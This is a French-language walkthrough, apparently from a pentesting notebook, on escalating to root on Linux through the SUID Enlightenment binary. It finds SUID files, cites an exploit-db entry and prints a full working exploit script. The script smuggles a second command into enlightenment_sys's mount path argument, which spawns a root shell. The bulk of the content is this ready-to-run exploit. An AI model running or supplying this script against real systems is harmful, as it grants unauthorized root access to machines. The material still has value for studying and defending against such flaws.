---
icon: id-card
---

# SUID (Enlightenment) - Élévation de privilèges Linux

Nous commençons par rechercher les fichiers SUID appartenant à notre utilisateur. Pour ce faire, exécutez la commande suivante :

```bash
find / -perm -4000 2>/dev/null
```

En analysant la sortie, nous remarquons la présence du binaire **enlightenment**.

<figure><img src="../../.gitbook/assets/image (769).png" alt=""><figcaption></figcaption></figure>

Nous explorons les vulnérabilités associées à ce binaire. Après quelques recherches, nous identifions un exploit applicable pour la version **0.25.4**.

{% embed url="https://www.exploit-db.com/exploits/51180" %}

<figure><img src="../../.gitbook/assets/image (770).png" alt=""><figcaption></figcaption></figure>

Cependant, en vérifiant la version actuelle d'Enlightenment installée sur le système, nous trouvons qu'il s'agit de la version **0.23.1**, une version plus ancienne.

<figure><img src="../../.gitbook/assets/image (771).png" alt=""><figcaption></figcaption></figure>

Nous testons l'exploit suivant pour exploiter la vulnérabilité :

```bash
#!/usr/bin/bash

file="/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys"
mkdir -p /tmp/net
mkdir -p "/dev/../tmp/;/tmp/exploit"
echo "/bin/sh" > /tmp/exploit
chmod a+x /tmp/exploit
${file} /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid=$(id -u), "/dev/../tmp/;/tmp/exploit" /tmp///net
rm -rf /tmp/exploit
rm -rf /tmp/net
```

```bash
./exploit.sh
```

Après l'exécution de l'exploit, nous obtenons un shell avec les privilèges root.

<figure><img src="../../.gitbook/assets/image (772).png" alt=""><figcaption></figcaption></figure>
